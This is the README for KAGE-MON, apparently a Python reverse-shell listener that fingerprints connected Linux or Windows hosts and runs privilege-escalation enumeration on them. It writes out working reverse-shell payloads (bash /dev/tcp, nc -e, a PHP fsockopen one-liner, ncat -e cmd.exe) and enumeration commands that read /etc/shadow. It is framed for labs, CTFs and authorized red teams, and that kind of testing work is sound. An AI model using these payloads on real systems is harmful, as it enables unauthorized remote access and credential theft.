# KAGE-MON

** The project is just for testing it would be improved in future!**

A Python reverse-shell listener with automatic OS detection and privilege enumeration.

Accept a reverse shell from Linux or Windows and get a working session with automatic OS detection and privilege enumeration already completed.

`KAGE-MON` is a single-file Python listener that fingerprints the target on connection, runs a platform-appropriate set of host checks, and then drops you into a framed command REPL where every response is unambiguous. No guessing where output ends on a raw socket.

Point any common reverse-shell payload at it, such as Bash `/dev/tcp`, `nc -e`, `ncat -e`, a PHP one-liner, or a compiled C reverse shell. `KAGE-MON` identifies the target, performs enumeration, and hands you the prompt without requiring changes to your payload.

---

## Requirements

- Python 3.10 or newer.
- No third-party dependencies. Everything uses the Python standard library.
- Works on POSIX and Windows as the listener platform.
- Supports both Linux and Windows targets.

## Installation and Usage

No installation required. Simply run the script:

```sh
python3 kage-mon.py
```

Or specify a listening interface and port:

```sh
python3 kage-mon.py 10.10.10.10 9001
```

**Default configuration:**
- Host: `0.0.0.0`
- Port: `9001`

## Quick Start

Start the listener:

```sh
$ python3 kage-mon.py

[*] KAGE-MON listening on 0.0.0.0:9001
[*] Waiting for reverse shell ...
```

Connect a reverse-shell payload to the listener.

### Linux

```sh
sh -i >& /dev/tcp/10.10.10.10/9001 0>&1
```

Other compatible payloads include:

```sh
nc 10.10.10.10 9001 -e sh
```

```sh
php -r '$s=fsockopen("10.10.10.10",9001);exec("sh <&3 >&3 2>&3");'
```

### Windows

```powershell
ncat.exe 10.10.10.10 9001 -e cmd.exe
```

### Compiled C

Compiled reverse-shell binaries can also connect directly.

- **Linux:** `dup2` / `execvp("sh")` implementation.
- **Windows:** Winsock / `CreateProcess("cmd.exe")` implementation.

When a connection is established, `KAGE-MON` detects the operating system, performs automatic enumeration, displays the results, and opens the interactive prompt.

### Example Session

```text
[+] Connection from 10.0.2.15:51134
[*] Probing OS ...
[+] Detected OS: LINUX
[*] Running auto-enumeration ...

[kernel] Linux victim 5.15.0-91-generic #101-Ubuntu SMP ...
[distro] PRETTY_NAME="Ubuntu 22.04.3 LTS"
[user] uid=1000(victim) gid=1000(victim) groups=1000(victim)

[sudo -l] User victim may run the following commands on victim:
    (ALL) NOPASSWD: /usr/bin/vim

[suid binaries] /usr/bin/sudo /usr/bin/passwd /usr/bin/mount ...

$ >
```

---

## Internal Commands

Commands beginning with `>` are handled locally by `KAGE-MON` and are never sent to the target.

| Command | Description |
|---|---|
| `>shellinfo` | Re-run the full enumeration. |
| `>info` | Alias for `>shellinfo`. |
| `>enum` | Alias for `>shellinfo`. |
| `>os` | Display the detected operating system. |
| `>help` | Display the internal command table. |
| `>cls` | Clear the local terminal. |
| `>exit` | Send `exit` to the target, close the shell, and return to the listener. |

All other commands are executed on the remote target.

Example:

```text
$ id
uid=1000(victim) gid=1000(victim) groups=1000(victim)

$ ls -la /home/victim
total 24
drwxr-xr-x 3 victim victim 4096 ...
```

---

## Automatic Enumeration

`KAGE-MON` executes a platform-specific set of commands after identifying the target operating system.

### Linux

| Check | Command |
|---|---|
| Kernel information | `uname -a` |
| Distribution | `/etc/os-release`, `/etc/issue` |
| Current user | `id; whoami` |
| Hostname / IP | `hostname`, `ip -4 addr` |
| `/root` access | `ls -la /root` |
| Shadow file readability | `cat /etc/shadow` |
| Passwordless sudo | `sudo -n true` |
| Sudo policy | `sudo -l` |
| SUID binaries | `find / -perm -4000 -type f` |
| Capabilities | `getcap -r /` |
| Cron | `crontab -l` |
| Docker socket | `ls -la /var/run/docker.sock` |
| Local users | `cut -d: -f1,3 /etc/passwd` |
| Running processes | `ps aux` |

### Windows

| Check | Command |
|---|---|
| System banner | `ver` |
| Current user | `whoami` |
| Hostname | `hostname` |
| IP configuration | `ipconfig` |
| User groups | `whoami /groups` |
| User privileges | `whoami /priv` |
| Local user information | `net user %USERNAME%` |
| Local administrators | `net localgroup administrators` |
| OS build | `systeminfo` filtered to OS Name / Version / Type |
| Installed hotfixes | `wmic qfe get HotFixID` |
| Antivirus product | WMI `SecurityCenter2 / AntiVirusProduct` |
| Services | `sc query state= all` |

**Windows privilege enumeration is particularly important.**

Privileges such as `SeImpersonatePrivilege` and `SeDebugPrivilege` can reveal potential privilege-escalation opportunities, depending on the system configuration and available attack paths.

---

## How It Works

### 1. Operating System Detection

Upon connection, `KAGE-MON` sends both identification probes in a single write:

```text
uname -s
ver
```

- `uname -s` returns the operating system name on Linux and produces an error on Windows.
- `ver` returns the Windows version and produces an error on Linux.

The first recognizable response determines the target platform. The `is not recognized` response is also used as a detection indicator for `cmd.exe`.

### 2. Framed Command Execution

Every command is wrapped with a unique end marker.

```text
Linux:    <command>; echo __END_<hex>__
Windows:  <command> & echo __END_<hex>__
```

The marker is regenerated for every command using:

```python
secrets.token_hex(4)
```

This prevents ordinary command output from being confused with the end-of-response marker.

`KAGE-MON` reads incoming data until the marker arrives, then removes:

1. The echoed command line.
2. The marker line itself.
3. Recognized prompt lines, such as:
   - `sh-5.1$`
   - `user@host:~$`
   - `PS C:\>`

The result is clean command output with explicit boundaries.

### 3. Command Separators

Linux and Windows use different command separators.

- Linux: `;`
- Windows: `&`

`KAGE-MON` selects the separator based on the detected operating system.

### 4. Newline Handling

The listener adapts newline characters to the target platform:

- Windows: `\r\n`
- POSIX: `\n`

### 5. Reconnection

The listener continuously waits for incoming connections.

When a session closes, either through `>exit` or a dropped connection, `KAGE-MON` returns to `accept()` and waits for another connection.

---

## Payload Compatibility

`KAGE-MON` supports reverse-shell payloads that connect a socket to standard input, output, and error streams.

It does not require a PTY on the target, allowing several non-interactive reverse-shell implementations to work.

| Payload | Platform |
|---|---|
| Bash `/dev/tcp` reverse shell | Linux |
| `nc -e sh` | Linux |
| `ncat.exe -e cmd.exe` | Windows |
| PHP `fsockopen()` reverse shell | Linux |
| C reverse shell using `dup2` and `execvp` | Linux |
| C reverse shell using Winsock and `CreateProcess` | Windows |

---

## Design Notes

- **No PTY:** Commands are executed through the target's shell. `cd` does not persist between commands because `Shell.run()` uses a fresh shell invocation for every request. This simplifies response framing.
- **No encoding assumptions:** Responses are decoded with `errors="replace"`. Binary output will not crash the listener, although it may display replacement characters.
- **Heuristic prompt filtering:** The prompt-filtering regex targets common formats, including `sh-5.1$`, `user@host:~$`, and `PS C:\>`. Unusual prompts may remain in the output. The end marker, not prompt detection, terminates reading.
- **Single client at a time:** Only one connection is handled at a time. After a session closes, the listener returns to `accept()`. Concurrent session handling through threading is a possible extension.

---

## Limitations

- **No PTY or job control:** `Ctrl-C` is not forwarded to a running command on the target.
- **Long-running commands:** These block the REPL until completion or timeout. If the marker never arrives, only the received output before timeout is available.
- **Deprecated WMIC:** Newer Windows builds have deprecated `wmic`. The listener handles unavailable commands gracefully using fallback checks, but hotfix and antivirus enumeration may return empty results on newer systems.
- **No file transfer:** Upload and download functionality is not implemented. The existing framing design could be extended with length-prefixed transfer messages.

---

## Safety and Authorization

`KAGE-MON` is a reverse-shell handler. It accepts inbound connections from remote execution payloads and provides command execution on the connected system.

This behavior overlaps with command-and-control tooling and may trigger antivirus or endpoint detection and response (EDR) systems.

Use it exclusively in authorized environments:

- Your own lab machines and virtual machines.
- Capture-the-flag (CTF) environments.
- Systems where you have explicit written authorization.
- Authorized red-team engagements with a defined scope.

Do not run it against systems or networks you do not own or have permission to test.
